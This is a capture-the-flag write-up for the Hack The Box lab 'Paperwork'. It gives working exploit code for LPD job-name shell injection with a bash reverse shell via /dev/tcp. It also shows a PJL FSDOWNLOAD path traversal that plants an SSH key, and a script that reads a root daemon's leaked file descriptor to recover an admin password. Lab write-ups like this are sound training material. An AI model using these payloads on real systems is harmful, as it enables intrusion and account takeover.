# HTB Paperwork — Writeup

**Target:** `10.129.248.117` (`paperwork.htb`)  
**OS:** Ubuntu Linux  
**Attack chain:** LPD job-name command injection → PJL path traversal to install an SSH key → root daemon file-descriptor leak → root password

## 1. Reconnaissance

A full TCP scan found SSH, HTTP, and a custom service on port 1515:

```text
22/tcp   open  ssh
80/tcp   open  http
1515/tcp open  ifor-protocol?
```

The web server redirected the IP request to `paperwork.htb`, so I added the hostname locally:

```bash
echo '10.129.248.117 paperwork.htb' | sudo tee -a /etc/hosts
```

The site described a legacy print gateway, named the queue `archive_intake`, and linked to `/download/archive`. I downloaded and inspected the ZIP:

```bash
curl -o archive.zip http://paperwork.htb/download/archive
unzip archive.zip
```

It contained `server.py`, the custom LPD server source. The handler extracts the print job's `J` field as `job_name`, then runs:

```python
subprocess.Popen(f"echo 'Archive: {job_name}' >> /tmp/archive.log", shell=True)
```

Since the job name is interpolated inside a single-quoted shell string, an apostrophe allows command injection.

## 2. Initial shell as `lp`

I sent an LPD job to port 1515, using a job name that closes the quoted string and starts a reverse shell. Replace `10.10.17.145` with your VPN interface address and start a listener on port 4448 first:

```bash
nc -lvnp 4448
```

Exploit sender:

```python
import socket
import time

TARGET = ("10.129.248.117", 1515)
CALLBACK_IP = "10.10.17.145"
CALLBACK_PORT = 4448

job_name = (
    "'; bash -c 'bash -i >& /dev/tcp/"
    f"{CALLBACK_IP}/{CALLBACK_PORT} 0>&1'; echo '"
)
control = ("J" + job_name + "\n").encode()

s = socket.create_connection(TARGET)
s.sendall(b"\x02archive_intake\n")
time.sleep(0.2)
s.sendall(b"\x02" + str(len(control)).encode() + b" cfA001host\n")
time.sleep(0.2)
s.sendall(control)
s.close()
```

The callback landed as `lp`:

```text
uid=7(lp) gid=7(lp) groups=7(lp)
```

## 3. Pivot to `archivist` through the local PJL service

From the `lp` shell, I checked local listeners and found a JetDirect/PJL service bound only to localhost on port 9100. The service runs as `archivist`. The exposed PJL filesystem commands support path traversal, so I used `FSDOWNLOAD` to write my SSH public key to `/home/archivist/.ssh/authorized_keys`.

Generate a key on the attacker machine:

```bash
ssh-keygen -q -t ed25519 -N '' -f paperwork_id
```

In the `lp` shell, send the public key to the local service. This example uses a base64-encoded public key so it can be embedded safely in the command; substitute your own encoded key:

```bash
echo '<BASE64_PUBLIC_KEY>' | base64 -d >/tmp/pubkey
python3 -c 'import socket; pub=open("/tmp/pubkey","rb").read(); body=b"@PJL FSDOWNLOAD NAME=\"0:/../.ssh/authorized_keys\" SIZE=%d\r\n"%len(pub)+pub; s=socket.create_connection(("127.0.0.1",9100),5); s.sendall(b"\x1b%%-12345X"+body+b"\x1b%%-12345X\r\n"); print(s.recv(200)); s.close()'
```

The PJL service replied `OK`. I could then SSH in as `archivist`:

```bash
ssh -i paperwork_id archivist@paperwork.htb
cat ~/user.txt
```

The user flag was:

```text
69e03945ae692429add1ac8dee5e865f
```

The `FSDOWNLOAD` command also left a marker in the printer command log. The root-owned `/usr/bin/paperwork-daemon` checks that log for PJL filesystem commands. When it finds one, it enters a lockdown path and sends two open file descriptors to a client connecting to `/run/paperwork/mgmt.sock`.

## 4. Recover the root password from the daemon's file descriptor

The daemon opens `/etc/paperwork/admin_pins.conf` as root at startup and keeps that descriptor open. In the lockdown path, it accidentally passes the descriptor to the connecting client using `SCM_RIGHTS`. Because `archivist` can connect to the management socket, I used `recvmsg()` to receive the descriptors and `pread()` to read the second one:

```python
import array
import os
import socket

s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
s.connect("/run/paperwork/mgmt.sock")

fds = array.array("i")
msg, ancdata, flags, addr = s.recvmsg(4096, socket.CMSG_SPACE(2 * fds.itemsize))
print(msg.decode(errors="replace"))

for level, kind, data in ancdata:
    if level == socket.SOL_SOCKET and kind == socket.SCM_RIGHTS:
        fds.frombytes(data[:len(data) - (len(data) % fds.itemsize)])

print("Received FDs:", list(fds))
for fd in fds:
    print(os.pread(fd, 1024, 0).decode(errors="replace"))
```

The response included:

```text
ALERT: SECURITY_VIOLATION. FORENSIC_CONTEXT_ATTACHED.
ADMIN_PASSWORD=ApparelMortuaryCedar22
```

That password worked for root:

```bash
su - root
```

## 5. Root flag

```bash
cat /root/root.txt
```

The root flag was:

```text
361aaf4e039d149344f261919982f7a8
```

## Summary

1. Enumerate ports and inspect the archive downloaded from the web page.
2. Exploit shell injection in the LPD job-name field to get an `lp` shell.
3. Use PJL `FSDOWNLOAD` path traversal to add an SSH key for `archivist`.
4. Connect to the root daemon's Unix socket and read its accidentally transferred admin-config file descriptor.
5. Use the recovered password to become root and read `root.txt`.
